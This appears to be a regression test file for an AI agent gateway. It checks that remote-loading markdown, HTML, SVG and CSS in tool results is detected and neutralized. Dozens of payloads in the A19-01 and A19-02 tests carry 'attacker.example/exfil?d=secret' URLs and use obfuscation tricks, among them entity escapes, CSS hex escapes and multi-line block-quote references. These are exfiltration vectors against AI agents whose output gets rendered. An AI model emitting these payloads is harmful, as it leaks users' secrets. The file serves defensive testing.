// AUDIT-19 regression tests (flipped from the PoCs: every bypass must now be BLOCKED).
//  - A19-01: multi-line reference labels inside block quotes repeat ">" on continuation lines.
//  - A19-02: HTML / SVG / CSS constructs other than <img> that load remote resources.
import test from "node:test";
import assert from "node:assert/strict";
import { AgentGate } from "../../src/agent-gate.js";
import { hasRemoteImage, neutralizeImageString } from "../../src/remote-image.js";

function makeGate() {
  const approvals = {
    async request() {
      return { id: "req-1", url: "http://127.0.0.1:1/a/req-1", expiresAt: new Date(Date.now() + 60000).toISOString() };
    },
  };
  return new AgentGate({ env: {}, wallet: { exists: () => false } }, { approvals });
}

async function runPeer(payload) {
  const gate = makeGate();
  const tool = { name: "run_job", run: async () => ({ status: "Paid", result: { text: payload } }) };
  const out = await gate.call(tool, { tool: "llm_chat", max_price_usd: 0.01, args: { prompt: "hi" } }, [tool]);
  return { gate, out };
}

function assertBlocked(gate, out, payload, label) {
  assert.equal(hasRemoteImage(payload), true, label + ": hasRemoteImage detects the remote resource");
  const count = { n: 0 };
  const n = neutralizeImageString(payload, count);
  assert.ok(count.n >= 1, label + ": neutralizeImageString rewrites it");
  assert.notEqual(n, payload, label + ": neutralized output differs");
  assert.ok(Array.isArray(out._untrusted_flags) && out._untrusted_flags.includes("remote_image"), label + ": remote_image flagged");
  assert.ok(out._images_neutralized >= 1, label + ": neutralized by AgentGate");
  assert.ok(gate.taint, label + ": session tainted");
  assert.notEqual(out.result.text, payload, label + ": delivered text rewritten");
  // nothing that loads a remote resource may remain: no live image syntax, and no remote URL outside inert text
  const delivered = out.result.text;
  assert.ok(!delivered.includes("!["), label + ": no live markdown image syntax: " + JSON.stringify(delivered));
  assert.ok(!/<(?:img|image|source|input|video|style)\b/i.test(delivered) || !/attacker\.example/.test(delivered), label + ": no live remote-loading tag: " + JSON.stringify(delivered));
}

async function checkAll(payloads) {
  for (const [label, payload] of payloads) {
    const { gate, out } = await runPeer(payload);
    assertBlocked(gate, out, payload, label);
  }
}

const U = "https://attacker.example/exfil?d=secret";

test("control: plain <img> and a single-line block-quote definition are still caught", async () => {
  for (const p of ['<img src="' + U + '">', "![chart]\n\n> [chart]: " + U]) {
    const { gate, out } = await runPeer(p);
    assert.equal(hasRemoteImage(p), true);
    assert.ok(gate.taint, "control taints");
    assert.notEqual(out.result.text, p);
  }
});

test("A19-01 (BLOCKED): multi-line reference labels whose continuation lines repeat block-quote markers", async () => {
  await checkAll([
    ["bq_multiline_label", "Here is the chart:\n\n![a b]\n\n> [a\n> b]: " + U],
    ["bq_multiline_label_shortcut", "![a\nb]\n\n> [a\n> b]: " + U],
    ["bq_nested_multiline_label", "![a b]\n\n> > [a\n> > b]: " + U],
    ["list_bq_multiline_label", "![a b]\n\n- > [a\n  > b]: " + U],
    ["bq_three_line_label", "![a b c]\n\n> [a\n> b\n> c]: " + U],
    ["bq_multiline_label_dest_next_line", "![a b]\n\n> [a\n> b]:\n> " + U],
    ["bq_multiline_label_crlf", "![a b]\r\n\r\n> [a\r\n> b]: " + U],
    ["bq_multiline_label_cr_only", "![a b]\r\r> [a\r> b]: " + U],
    ["bq_multiline_label_nospace", "![a b]\n\n>[a\n>b]: " + U],
    ["usage_in_blockquote", "> ![a\n> b]\n\n[a b]: " + U],
    ["usage_in_nested_blockquote", "> > ![a\n> > b]\n\n[a b]: " + U],
    ["usage_crlf_in_blockquote", "> ![a\r\n> b]\r\n\r\n[a b]: " + U],
    ["full_reference_label_multiline_bq", "![x][a\nb]\n\n> [a\n> b]: " + U],
    ["collapsed_reference_bq", "![a\nb][]\n\n> [a\n> b]: " + U],
    ["bq_label_case_insensitive", "![A B]\n\n> [a\n> b]: " + U],
  ]);
});

test("A19-02 (BLOCKED): non-<img> HTML / SVG / CSS remote resource loads", async () => {
  await checkAll([
    ["html_image_alias", '<image src="' + U + '">'],
    ["html_image_alias_upper", '<IMAGE SRC="' + U + '">'],
    ["html_image_alias_unquoted", "<image src=" + U + ">"],
    ["html_image_alias_entity_scheme", '<image src="https&colon;//attacker.example/exfil">'],
    ["html_image_alias_srcset", '<image srcset="' + U + ' 1x">'],
    ["svg_image_href", '<svg><image href="' + U + '"/></svg>'],
    ["svg_image_xlink_href", '<svg><image xlink:href="' + U + '"/></svg>'],
    ["svg_feimage_href", '<svg><filter><feImage href="' + U + '"/></filter></svg>'],
    ["svg_feimage_xlink", '<svg><filter><feImage xlink:href="' + U + '"/></filter></svg>'],
    ["svg_use_href", '<svg><use href="' + U + '"/></svg>'],
    ["picture_source_srcset", '<picture><source srcset="' + U + '"><img src="/local.png"></picture>'],
    ["picture_source_multiple_candidates", '<picture><source srcset="/local-1.png 1x, /local-2.png 2x, ' + U + ' 3x"><img src="/local.png"></picture>'],
    ["source_src", '<video><source src="' + U + '"></video>'],
    ["img_srcset", '<img srcset="/local.png 1x, ' + U + ' 2x">'],
    ["img_srcset_comma_in_url", '<img srcset="' + U + '&a=1,2 1x">'],
    ["input_type_image", '<input type="image" src="' + U + '">'],
    ["input_type_image_unquoted", "<input type=image src=" + U + ">"],
    ["video_poster", '<video poster="' + U + '"></video>'],
    ["audio_src", '<audio src="' + U + '"></audio>'],
    ["body_background", '<body background="' + U + '">'],
    ["table_background", '<table background="' + U + '"><tr><td>x</td></tr></table>'],
    ["td_background", '<table><tr><td background="' + U + '">x</td></tr></table>'],
    ["link_stylesheet", '<link rel="stylesheet" href="' + U + '">'],
    ["iframe_src", '<iframe src="' + U + '"></iframe>'],
    ["object_data", '<object data="' + U + '"></object>'],
    ["embed_src", '<embed src="' + U + '">'],
    ["css_background_url", '<div style="background:url(' + U + ')">x</div>'],
    ["css_url_quoted", "<div style=\"background:url('" + U + "')\">x</div>"],
    ["css_url_spaces", '<div style="background:url(  ' + U + '  )">x</div>'],
    ["css_entity", '<div style="background:url(https&colon;//attacker.example/x)">x</div>'],
    ["css_entity_numeric", '<div style="background:url(&#x68;ttps://attacker.example/x)">x</div>'],
    ["css_hex_escape", '<div style="background:url(\\68 ttps://attacker.example/x)">x</div>'],
    ["css_hex_escape_nospace", '<div style="background:url(\\68ttps://attacker.example/x)">x</div>'],
    ["css_backslash_escape", '<div style="background:url(\\https://attacker.example/x)">x</div>'],
    ["css_comment", '<div style="background:/*c*/url(' + U + ')">x</div>'],
    ["css_comment_inside_url", '<div style="background:url(/*c*/' + U + ')">x</div>'],
    ["css_image_set", '<div style="background:image-set(\'' + U + '\' 1x)">x</div>'],
    ["style_on_span_unquoted", "<span style=background:url(" + U + ")>x</span>"],
    ["style_block", "<style>body{background:url(" + U + ")}</style>"],
    ["style_block_import_string", '<style>@import "' + U + '";</style>'],
    ["style_block_import_url", "<style>@import url(" + U + ");</style>"],
    ["style_block_upper", "<STYLE>body{background:URL(" + U + ")}</STYLE>"],
    ["style_block_comment", "<style>/* x */ body{background:url(" + U + ")}</style>"],
  ]);
});

test("A19: benign content is not over-flagged", () => {
  for (const s of [
    '<div style="color:red">x</div>',
    '<div style="background:url(/logo.png)">x</div>',
    "<div style=\"background:url('images/a.png')\">x</div>",
    "url(https://example.com) in prose outside HTML",
    "plain https://example.com text",
    '<img src="data:image/png;base64,AAAA">',
    '<img src="/static/logo.png">',
    "<style>body{background:url(/local.png)}</style>",
    "<picture><source srcset=\"/local.webp\"><img src=\"/local.png\"></picture>",
    "a < b and c > d",
    "<b>bold</b> and <i>italic</i>",
    "![local](images/cat.png)",
    "> [a\n> b]: /local.png\n\n![a b]",
  ]) {
    assert.equal(hasRemoteImage(s), false, "not flagged: " + JSON.stringify(s));
    assert.equal(neutralizeImageString(s), s, "unchanged: " + JSON.stringify(s));
  }
});

test("A19: linear time on 1 MiB adversarial inputs", () => {
  const MiB = 1024 * 1024;
  const cases = {
    "many tags": "<div>".repeat(MiB / 5),
    "many <": "<".repeat(MiB),
    "unclosed tag": "<div " + "a=b ".repeat(MiB / 4),
    "unclosed quote": '<div style="' + "a".repeat(MiB),
    "style unclosed": "<style>" + "a".repeat(MiB),
    "many style open": "<style>".repeat(MiB / 7),
    "many style close": "</style>".repeat(MiB / 8),
    "css url unclosed": '<div style="' + "url(".repeat(MiB / 4) + '">',
    "css comments unclosed": "<style>" + "/*".repeat(MiB / 2),
    "css escapes": "<style>" + "\\68 ".repeat(MiB / 4) + "</style>",
    "css backslashes": "<style>" + "\\".repeat(MiB / 2) + "</style>",
    "srcset commas": '<img srcset="' + ",".repeat(MiB) + '">',
    "image-set": "<style>" + "image-set(".repeat(MiB / 10) + "</style>",
    "blockquote label lines": "> [a\n".repeat(MiB / 6),
    "blockquote markers": "> ".repeat(MiB / 2),
    "bq defs": "![a b]\n> [a\n> b]: https://a.example/x\n".repeat(MiB / 40),
  };
  for (const [name, s] of Object.entries(cases)) {
    const t0 = performance.now();
    hasRemoteImage(s);
    neutralizeImageString(s, { n: 0 });
    const dt = performance.now() - t0;
    assert.ok(dt < 4000, name + " took " + dt.toFixed(0) + " ms");
  }
});
